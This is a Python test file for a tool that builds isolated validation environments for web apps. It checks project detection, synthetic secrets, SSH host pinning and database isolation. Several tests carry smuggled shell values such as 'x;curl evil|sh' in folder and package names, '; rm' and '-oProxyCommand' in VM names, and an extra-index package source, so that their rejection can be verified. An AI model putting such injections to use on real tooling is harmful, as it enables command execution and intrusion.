"""Generic isolated environments: detection without running anything, synthetic settings, how environments are
reached (no shell injection through the registry), and the sign-up choice."""

import json
import os
from pathlib import Path
import shlex
import tempfile
import unittest
from unittest import mock

from aegis.local_validation import autoplan, envbuild
from aegis.local_validation.control import DOCKER_VM, vm_command


def write(root, rel, text):
    path = os.path.join(root, rel)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as f:
        f.write(text)


class Detect(unittest.TestCase):
    def test_fastapi_project_with_settings_migrations_and_postgres(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "backend/pyproject.toml", '[project]\nname="x"\nrequires-python=">=3.14"\ndependencies=["fastapi>=0.1", "psycopg[binary]"]\n')
            write(d, "backend/alembic.ini", "")
            write(d, "backend/app/main.py", "from fastapi import FastAPI\napp = FastAPI(title='x')\n")
            write(d, "backend/app/core/config.py", "class Settings(BaseSettings):\n    SECRET_KEY: str\n    DATABASE_URL: PostgresDsn\n"
                  "    FIRST_SUPERUSER: EmailStr\n    FIRST_SUPERUSER_PASSWORD: str\n    PORT: int = 1\n")
            write(d, ".env", "SECRET_KEY=real-looking")  # never read
            p = envbuild.detect(d)
        self.assertEqual((p["framework"], p["root"], p["entry"], p["database"], p["python_minor"]), ("fastapi", "backend", "app.main:app", "postgres", 14))
        self.assertTrue(p["alembic"])
        self.assertEqual([s["name"] for s in p["settings"]], ["SECRET_KEY", "DATABASE_URL", "FIRST_SUPERUSER", "FIRST_SUPERUSER_PASSWORD"])
        env, admin = envbuild.synthetic_settings(p["settings"], "postgres", "postgresql+psycopg://vulnix:x@127.0.0.1:5432/vx")
        self.assertEqual(env["DATABASE_URL"], "postgresql+psycopg://vulnix:x@127.0.0.1:5432/vx")
        self.assertEqual(admin["username"], env["FIRST_SUPERUSER"])
        self.assertEqual(admin["password"], env["FIRST_SUPERUSER_PASSWORD"])
        self.assertNotIn("real-looking", str(env))

    def test_firebase_project_started_by_its_dockerfile(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "requirements.txt", "fastapi\nfirebase-admin\n")
            write(d, "main_old.py", "from fastapi import FastAPI\napp = FastAPI()\n")  # an old copy at the top: not the entry
            write(d, "app/main.py", "from fastapi import FastAPI\nimport firebase_admin\nimport os\napp = FastAPI()\n"
                  "S = os.getenv('WATCH_TOKEN_SECRET')\nA = os.environ.get('ADMIN_UIDS', '')\nK = os.environ['STRIPE_SECRET_KEY']\n")
            write(d, "Dockerfile", "FROM python\nCMD exec uvicorn app.main:app --host 0.0.0.0\n")
            write(d, "firestore.rules", "rules_version = '2';\n")
            p = envbuild.detect(d)
        self.assertEqual((p["entry"], p["database"], p["rules"]), ("app.main:app", "firebase", "firestore.rules"))
        self.assertEqual(p["env_names"], ["ADMIN_UIDS", "STRIPE_SECRET_KEY", "WATCH_TOKEN_SECRET"])
        env = envbuild.emulator_settings(p["env_names"])
        self.assertEqual(env["ADMIN_UIDS"], envbuild.FIREBASE_ADMIN_UID)
        self.assertTrue(env["GOOGLE_CLOUD_PROJECT"].startswith("demo-"))  # never a real project
        self.assertEqual(env["FIRESTORE_EMULATOR_HOST"], "127.0.0.1:8080")
        self.assertEqual(set(envbuild.signing_secrets(p["env_names"])), {"WATCH_TOKEN_SECRET"})  # *_SECRET_KEY of a vendor stays unset

    def test_factory_app_named_by_compose_with_poetry_and_env_database(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "pyproject.toml", '[tool.poetry.dependencies]\npython = "^3.10"\nfastapi = "^0.103"\nuvicorn = {extras = ["standard"], version = "^0.23"}\n'
                  'internal-lib = {git = "https://example.invalid/x.git"}\n')
            write(d, "poetry.lock", '[[package]]\nname = "fastapi"\nversion = "0.103.2"\n[[package]]\nname = "uvicorn"\nversion = "0.23.2"\n'
                  '[[package]]\nname = "pydantic"\nversion = "2.4.2"\ngroups = ["main"]\n[[package]]\nname = "pytest"\nversion = "8"\ngroups = ["dev"]\n'
                  '[[package]]\nname = "pywin32"\nversion = "1"\ngroups = ["main"]\nmarkers = "sys_platform == \\"win32\\""\n')
            write(d, "docker-compose.yml", 'services:\n  web:\n    command: bash -c "alembic upgrade head && uvicorn main:app --port 8091"\n')
            write(d, "app/init_app.py", "from fastapi import FastAPI\ndef init_app():\n    app = FastAPI()\n    return app\n")
            write(d, "app/main.py", "import os\nfrom init_app import init_app\napp = init_app()\nH = os.getenv('POSTGRES_SERVER')\n"
                  "P = os.getenv('POSTGRES_PASSWORD')\nK = os.getenv('JWT_SECRET_KEY')\nimport psycopg2\n")
            write(d, "app/alembic.ini", "")
            p = envbuild.detect(d)
        self.assertEqual((p["framework"], p["root"], p["deps_root"], p["entry"], p["python_minor"]), ("fastapi", "app", "", "main:app", 10))
        # the indirect pin comes along; dev-only and Windows-only packages do not; git/path sources are never fetched by name
        self.assertEqual(p["dependencies"], ["fastapi==0.103.2", "uvicorn[standard]==0.23.2", "pydantic==2.4.2"])
        self.assertTrue(p["alembic"])
        env = envbuild.database_env(p["env_names"], "postgresql://vulnix:pw@127.0.0.1:5432/vx", "vulnix", "pw", "vx")
        self.assertEqual((env["POSTGRES_SERVER"], env["POSTGRES_PASSWORD"]), ("127.0.0.1", "pw"))
        self.assertIn("JWT_SECRET_KEY", envbuild.signing_secrets(p["env_names"]))

    def test_seeded_privileged_accounts_with_literal_passwords(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "init.py", "def load(db):\n    create_user(db, username='boss', password=secrets.token_hex(), role=Role.OWNER)\n"
                  "    create_user(db, username='mike', password='kaylee123', role=Role.EMPLOYEE)\n"
                  "    create_user(db, username='c1', password='pw', role=Role.CUSTOMER)\n")
            finding = envbuild.hardcoded_credentials(Path(d))
            admin = envbuild.test_admin_from_code(Path(d))
        # the finding names every literal-password account and never the password; the random one is not literal
        self.assertEqual([(f["username"], f["privileged"]) for f in finding], [("mike", True), ("c1", False)])
        self.assertNotIn("kaylee123", json.dumps(finding))
        # the test account: privileged ones only
        self.assertEqual((admin["username"], admin["password"]), ("mike", "kaylee123"))

    def test_flask_entry_and_unsupported_project(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "requirements.txt", "flask\n")
            write(d, "app.py", "from flask import Flask\nweb = Flask(__name__)\nif __name__ == '__main__':\n    web.run(debug=True)\n")
            p = envbuild.detect(d)
            self.assertEqual((p["framework"], p["entry"], p["root"]), ("flask", "app:web", ""))
        with tempfile.TemporaryDirectory() as d:
            write(d, "main.go", "package main")
            with self.assertRaises(envbuild.BuildError):
                envbuild.detect(d)


class Untrusted(unittest.TestCase):
    def test_only_index_packages_are_fetched(self):
        ok = ["flask==2.2.2", "connexion[swagger-ui]==2.14.2", "fastapi[standard]>=0.1,<1.0", "swagger-ui-bundle"]
        bad = ["-e .", ".", "file:../x", "pkg @ file:///x", "--extra-index-url http://x", "x;curl evil|sh"]
        self.assertTrue(all(envbuild.REQUIREMENT.match(x) for x in ok))
        self.assertFalse(any(envbuild.REQUIREMENT.match(x) and "|" not in x and "@" not in x for x in bad[:5]))

    def test_folder_names_from_the_code_never_reach_a_shell(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "x;curl evil|sh;/requirements.txt", "flask\n")
            write(d, "x;curl evil|sh;/app.py", "from flask import Flask\nweb = Flask(__name__)\nif __name__ == '__main__':\n    web.run()\n")
            with self.assertRaises(envbuild.BuildError):
                envbuild.build(d, "vm-none", "slot", 8000, {}, "p/")
        self.assertIsNone(envbuild.SAFE_PREFIX.match("a;b/"))


class Reach(unittest.TestCase):
    def test_container_on_another_machine_is_reached_with_quoted_arguments(self):
        import json as _json
        d = tempfile.mkdtemp()
        self.addCleanup(lambda: __import__("shutil").rmtree(d, ignore_errors=True))
        reg = os.path.join(d, "hosts.json")  # a test registry, never the operator's own
        with open(reg, "w") as f:
            _json.dump({"hosts": [{"user": "ops", "host": "10.0.0.2", "host_key": "ssh-ed25519 " + "A" * 68}]}, f)
        os.chmod(reg, 0o600)
        with mock.patch.dict(os.environ, {"VULNIX_MANAGED_HOSTS": reg}):
            cmd = vm_command("docker/ops/10.0.0.2/vx-app", "echo $HOME; rm -rf /tmp/x")
        self.assertEqual(cmd[:5], ["ssh", "-F", "/dev/null", "-o", "BatchMode=yes"])
        self.assertEqual(shlex.split(cmd[-1]), ["docker", "exec", "-i", "vx-app", "bash", "-lc", "echo $HOME; rm -rf /tmp/x"])
        self.assertEqual(vm_command("vulnix-env", "true")[:3], ["limactl", "shell", "vulnix-env"])

    def test_registry_vm_names_cannot_smuggle_options_or_commands(self):
        for bad in ("docker/x/host;rm/vx-a", "docker/-oProxyCommand=x/h/vx-a", "docker/u/h/notvx", "docker/u/h/vx-a b"):
            self.assertIsNone(DOCKER_VM.match(bad), bad)


class SignUp(unittest.TestCase):
    def test_explicit_signup_is_preferred_over_an_admin_create_user(self):
        spec = {"paths": {"/api/users/": {"post": {"requestBody": {"content": {"application/json": {"schema": {"type": "object", "properties": {"email": {"type": "string"}}}}}}}},
                          "/api/users/signup": {"post": {"requestBody": {"content": {"application/json": {"schema": {"type": "object", "properties": {"email": {"type": "string"}}}}}}}}}}
        calls = []
        orig = autoplan._call
        autoplan._call = lambda url, *a, **k: (calls.append(url), (400, {}, {}))[1]
        try:
            autoplan.app_accounts(spec, "http://127.0.0.1:9", "n")
        finally:
            autoplan._call = orig
        self.assertTrue(calls and calls[0].endswith("/api/users/signup"))


if __name__ == "__main__":
    unittest.main()


class ManagedHosts(unittest.TestCase):
    """Code goes only to machines the operator registered, over SSH with the host key pinned (never learned)."""

    KEY = "ssh-ed25519 " + "A" * 68

    def _registry(self, hosts, mode=0o600):
        import json as _json
        d = tempfile.mkdtemp()
        self.addCleanup(lambda: __import__("shutil").rmtree(d, ignore_errors=True))
        path = os.path.join(d, "managed-hosts.json")
        with open(path, "w") as f:
            _json.dump({"hosts": hosts}, f)
        os.chmod(path, mode)
        patcher = mock.patch.dict(os.environ, {"VULNIX_MANAGED_HOSTS": path})
        patcher.start()
        self.addCleanup(patcher.stop)
        return path

    def test_unregistered_or_unpinned_hosts_are_refused(self):
        from aegis.local_validation.control import vm_command
        self._registry([{"user": "ops", "host": "10.0.0.2", "host_key": self.KEY}, {"user": "ops", "host": "10.0.0.3"}])
        for vm in ("docker/ops/10.0.0.9/vx-a", "docker/root/10.0.0.2/vx-a", "docker/ops/10.0.0.3/vx-a"):
            with self.assertRaises(ValueError):
                vm_command(vm, "true")

    def test_registered_host_uses_the_pinned_key_only(self):
        from aegis.local_validation.control import vm_command
        path = self._registry([{"user": "ops", "host": "10.0.0.2", "host_key": self.KEY}])
        cmd = vm_command("docker/ops/10.0.0.2/vx-a", "true")
        self.assertIn("StrictHostKeyChecking=yes", cmd)
        self.assertIn("PasswordAuthentication=no", cmd)
        self.assertIn(f"UserKnownHostsFile={path}.10.0.0.2.known_hosts", cmd)
        self.assertEqual(cmd[1:3], ["-F", "/dev/null"])  # the operator's ssh config cannot redirect the connection
        self.assertEqual(open(path + ".10.0.0.2.known_hosts").read(), f"10.0.0.2 {self.KEY}\n")
        self.assertEqual(os.stat(path + ".10.0.0.2.known_hosts").st_mode & 0o777, 0o600)

    def test_a_registry_others_can_read_is_refused(self):
        from aegis.local_validation.control import vm_command
        self._registry([{"user": "ops", "host": "10.0.0.2", "host_key": self.KEY}], mode=0o644)
        with self.assertRaises(ValueError):
            vm_command("docker/ops/10.0.0.2/vx-a", "true")


class StorageStub(unittest.TestCase):
    """The Cloud Storage stand-in answers at once and keeps nothing."""

    def test_answers_without_storing(self):
        import json as _json
        import threading
        import urllib.error
        import urllib.request
        from http.server import ThreadingHTTPServer
        from aegis.local_validation.stub_storage import Stub
        srv = ThreadingHTTPServer(("127.0.0.1", 0), Stub)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.shutdown)
        u = f"http://127.0.0.1:{srv.server_address[1]}"
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        opener.open(urllib.request.Request(u + "/upload/storage/v1/b/b/o?name=a", data=b"x", method="POST")).read()
        self.assertEqual(_json.load(opener.open(u + "/storage/v1/b/b/o"))["items"], [])  # nothing was kept
        with self.assertRaises(urllib.error.HTTPError) as e:
            opener.open(urllib.request.Request(u + "/storage/v1/b/b/o/a", method="DELETE"))
        self.assertEqual(e.exception.code, 404)
        e.exception.close()


class StateIsolation(unittest.TestCase):
    """Each copy owns its database and port; every caller of a change starts from the seeded snapshot."""

    def test_two_slots_never_share_a_database_or_port(self):
        from aegis.local_validation import vmprep
        with tempfile.TemporaryDirectory() as d:
            for name, port, db in (("app", 8000, "vx_app"), ("app-fix", 8010, "vx_app_fix")):
                Path(d, name, "dyn").mkdir(parents=True)
                Path(d, name, "dyn", "app.json").write_text(json.dumps({"database": "postgres", "db_name": db, "port": port, "env": {}}))
            vmprep.check_identity("app-fix", {"database": "postgres", "db_name": "vx_app_fix", "port": 8010, "env": {}}, Path(d))
            with self.assertRaises(SystemExit):  # the copy pointing at the original's database
                vmprep.check_identity("app-fix", {"database": "postgres", "db_name": "vx_app", "port": 8010, "env": {}}, Path(d))
            with self.assertRaises(SystemExit):
                vmprep.check_identity("app-fix", {"database": "postgres", "db_name": "vx_app_fix", "port": 8000, "env": {}}, Path(d))

    def test_sqlite_snapshot_restores_the_seeded_state(self):
        import sqlite3

        from aegis.local_validation import vmprep
        with tempfile.TemporaryDirectory() as d:
            db = Path(d, "app.db")
            app = {"database": "sqlite", "env": {"DATABASE_URL": f"sqlite:///{db}"}}
            c = sqlite3.connect(db); c.execute("create table u(role text)"); c.execute("insert into u values('Customer')"); c.commit()
            self.assertTrue(vmprep.snapshots_supported(app))
            self.assertTrue(vmprep.save_snapshot(app, Path(d), "seeded"))
            c.execute("update u set role='Employee'"); c.commit(); c.close()
            self.assertTrue(vmprep.restore_snapshot(app, Path(d), "seeded"))
            c = sqlite3.connect(db)
            self.assertEqual(c.execute("select role from u").fetchall(), [("Customer",)])
            c.close()
            self.assertFalse(vmprep.restore_snapshot(app, Path(d), "missing"))
            self.assertFalse(vmprep.snapshots_supported({"database": "firebase", "env": {}}))

    def test_a_sqlite_file_named_in_the_code_is_found_only_inside_the_copy(self):
        from aegis.local_validation import vmprep
        with tempfile.TemporaryDirectory() as d:
            app = Path(d, "app"); app.mkdir(); Path(app, "database").mkdir()
            Path(app, "config.py").write_text("URI = 'sqlite:///' + os.path.join(root, 'database/database.db')\n")
            self.assertIsNone(vmprep.discover_sqlite(app))  # not created yet: unknown, never guessed
            Path(app, "database", "database.db").write_bytes(b"SQLite format 3\x00" + b"\0" * 100)
            self.assertEqual(vmprep.discover_sqlite(app), Path(app, "database", "database.db").resolve())
            Path(app, "other.py").write_text("DB = 'sqlite:///' + 'cache.sqlite'\n")
            Path(app, "cache.sqlite").write_bytes(b"SQLite format 3\x00")
            self.assertIsNone(vmprep.discover_sqlite(app))  # two candidates: not certain which is the app's database
            Path(app, "cache.sqlite").unlink()
            Path(app, "database", "database.db").unlink()
            outside = Path(d, "outside.db"); outside.write_bytes(b"SQLite format 3\x00")
            Path(app, "database", "database.db").symlink_to(outside)
            self.assertIsNone(vmprep.discover_sqlite(app))  # a link out of the isolated copy is never used
            Path(app, "database", "database.db").unlink()
            Path(app, "database", "database.db").write_text("not a database")
            self.assertIsNone(vmprep.discover_sqlite(app))
